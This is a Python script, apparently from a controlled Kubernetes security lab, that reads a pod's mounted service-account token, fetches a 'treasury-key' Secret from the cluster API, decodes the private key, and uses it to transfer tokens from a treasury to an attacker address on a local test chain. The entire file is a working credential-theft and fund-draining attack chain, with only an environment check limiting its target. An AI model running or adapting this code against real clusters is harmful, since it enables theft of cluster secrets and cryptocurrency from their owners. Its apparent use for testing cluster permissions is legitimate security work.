"""Controlled web-Pod execution: mounted SA credential -> test Secret -> local chain."""

import base64
import json
import os
import ssl
import sys
import urllib.error
import urllib.request

from transfer import direct_transfer
from kcg_logging import get_logger


SECRET_URL = "https://kubernetes.default.svc/api/v1/namespaces/wallet/secrets/treasury-key"
SA_DIR = "/var/run/secrets/kubernetes.io/serviceaccount"
log = get_logger("pod_attack")


def get_secret() -> tuple[int, dict | None]:
    token = open(f"{SA_DIR}/token").read().strip()
    ca = ssl.create_default_context(cafile=f"{SA_DIR}/ca.crt")
    request = urllib.request.Request(SECRET_URL, headers={"Authorization": f"Bearer {token}",
                                                         "Accept": "application/json"})
    log.info("Kubernetes Secret GET requested namespace=wallet name=treasury-key subject=system:serviceaccount:web:web-sa")
    try:
        with urllib.request.urlopen(request, context=ca, timeout=8) as response:
            log.info("Kubernetes Secret GET response http_status=%d", response.status)
            return response.status, json.load(response)
    except urllib.error.HTTPError as exc:
        log.warning("Kubernetes Secret GET response http_status=%d", exc.code)
        return exc.code, None


def main() -> None:
    if len(sys.argv) != 4 or sys.argv[1] not in {"probe", "transfer"}:
        raise SystemExit("Expected probe|transfer and public treasury/attacker addresses")
    if os.environ.get("KCG_RPC_URL") != "http://anvil.chain.svc.cluster.local:8545":
        raise SystemExit("Wrong RPC target")
    mode, treasury, attacker = sys.argv[1:]
    log.info("execution started location=web/dapp mode=%s subject=system:serviceaccount:web:web-sa sa_token_file_available=%s",
             mode, os.path.isfile(f"{SA_DIR}/token"))
    code, secret = get_secret()
    if mode == "probe":
        print(json.dumps({"secret_http_status": code, "subject": "system:serviceaccount:web:web-sa"}))
        return
    if code != 200 or not secret:
        log.warning("direct transfer skipped reason=secret_access_failed http_status=%d", code)
        raise SystemExit("Secret access did not succeed")
    key = base64.b64decode(secret["data"]["private_key"]).decode().strip()
    log.info("Secret key material decoded; direct transfer starting wallet_api_used=false")
    result = direct_transfer(key, os.environ["KCG_TOKEN_CONTRACT"], treasury, attacker)
    print(json.dumps({"secret_http_status": code, "wallet_api_used": False, **result}))


if __name__ == "__main__":
    main()
